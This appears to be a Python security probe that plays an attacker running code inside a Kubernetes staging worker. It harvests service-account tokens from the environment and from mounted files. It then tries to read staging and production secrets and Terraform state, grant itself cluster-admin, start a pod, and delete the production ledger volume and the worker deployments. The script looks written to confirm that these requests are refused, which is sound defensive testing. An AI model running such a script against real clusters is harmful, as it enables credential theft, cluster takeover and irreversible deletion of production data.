"""What a stranger tries who can run code inside the worker of staging. Nothing of it belongs to the project itself."""

import contextlib
import json
import os
import re
import ssl
import sys
import urllib.error
import urllib.request
from pathlib import Path

KEY = re.compile(rb"eyJ[\w-]+\.eyJ[\w-]+\.[\w-]+")  # Every token of an account looks like this.
IMAGE = sys.argv[1]
POD = {"metadata": {"name": "stranger"}, "spec": {
    "terminationGracePeriodSeconds": 0, "automountServiceAccountToken": False,
    "securityContext": {"runAsNonRoot": True, "runAsUser": 65534, "seccompProfile": {"type": "RuntimeDefault"}},
    "containers": [{"name": "stranger", "image": IMAGE, "imagePullPolicy": "Never", "command": ["sleep", "3600"],
                    "securityContext": {"allowPrivilegeEscalation": False, "capabilities": {"drop": ["ALL"]}}}]}}
CROWN = {"metadata": {"name": "stranger"}, "roleRef": {"apiGroup": "rbac.authorization.k8s.io", "kind": "ClusterRole", "name": "cluster-admin"},
         "subjects": [{"kind": "ServiceAccount", "name": "worker", "namespace": "rewards-staging"}]}
# The last two stop the program in which the stranger sits, or make the damage that nobody can undo.
DOORS = [
    ("read the password of staging", "GET", "/api/v1/namespaces/rewards-staging/secrets/source", None),
    ("read the state of staging", "GET", "/api/v1/namespaces/state-staging/secrets/tfstate-default-rewards", None),
    ("read the password of production", "GET", "/api/v1/namespaces/rewards-production/secrets/source", None),
    ("read the state of production", "GET", "/api/v1/namespaces/state-production/secrets/tfstate-default-rewards", None),
    ("become the administrator", "POST", "/apis/rbac.authorization.k8s.io/v1/clusterrolebindings", CROWN),
    ("start a program in staging", "POST", "/api/v1/namespaces/rewards-staging/pods", POD),
    ("delete the ledger of production", "DELETE", "/api/v1/namespaces/rewards-production/persistentvolumeclaims/ledger", None),
    ("delete the worker of production", "DELETE", "/apis/apps/v1/namespaces/rewards-production/deployments/worker", None),
    ("delete the worker of staging", "DELETE", "/apis/apps/v1/namespaces/rewards-staging/deployments/worker", None),
]


def find_keys(variables=os.environ, mounts="/proc/self/mounts"):
    """Look for tokens wherever a program gets its secrets: in the variables, and in each file and folder that somebody has mounted.

    One of these folders is /var/run/secrets/kubernetes.io/serviceaccount, where Kubernetes itself puts one.
    """
    texts = [value.encode(errors="replace") for value in variables.values()]
    for line in Path(mounts).read_text().splitlines():
        _, place, kind, *_ = line.split()
        if place == "/" or kind in ("cgroup", "cgroup2", "devpts", "mqueue", "proc", "sysfs"):  # The image of the program, and Linux itself.
            continue
        place = re.sub(r"\\([0-7]{3})", lambda sign: chr(int(sign[1], 8)), place)  # Linux writes a space as \040 there.
        for file in [place, *(os.path.join(folder, name) for folder, _, names in os.walk(place) for name in names)]:
            with contextlib.suppress(OSError):  # A file that is not for this user.
                if os.path.isfile(file):
                    texts.append(Path(file).read_bytes())
    return [*dict.fromkeys(key.decode() for text in texts for key in KEY.findall(text))]


def knock(method, path, body=None, key=None):
    """Try a door of the API. It says 401 if it does not know who asks, 403 if it knows and refuses, and 0 if nobody answers."""
    headers = {"Content-Type": "application/json", **({"Authorization": f"Bearer {key}"} if key else {})}
    request = urllib.request.Request("https://10.43.0.1" + path, method=method, headers=headers, data=None if body is None else json.dumps(body).encode())
    trust = ssl._create_unverified_context()  # A stranger does not care whom they are talking to.
    try:
        with urllib.request.urlopen(request, timeout=10, context=trust) as answer:
            return answer.status
    except urllib.error.HTTPError as error:
        return error.code
    except OSError:
        return 0


def main():
    key = next((key for key in find_keys() if knock("GET", "/api", key=key) == 200), None)  # A key of another place opens nothing here.
    for door, method, path, body in DOORS:
        print(json.dumps({"door": door, "status": knock(method, path, body, key), "key": bool(key)}), flush=True)


if __name__ == "__main__":
    main()
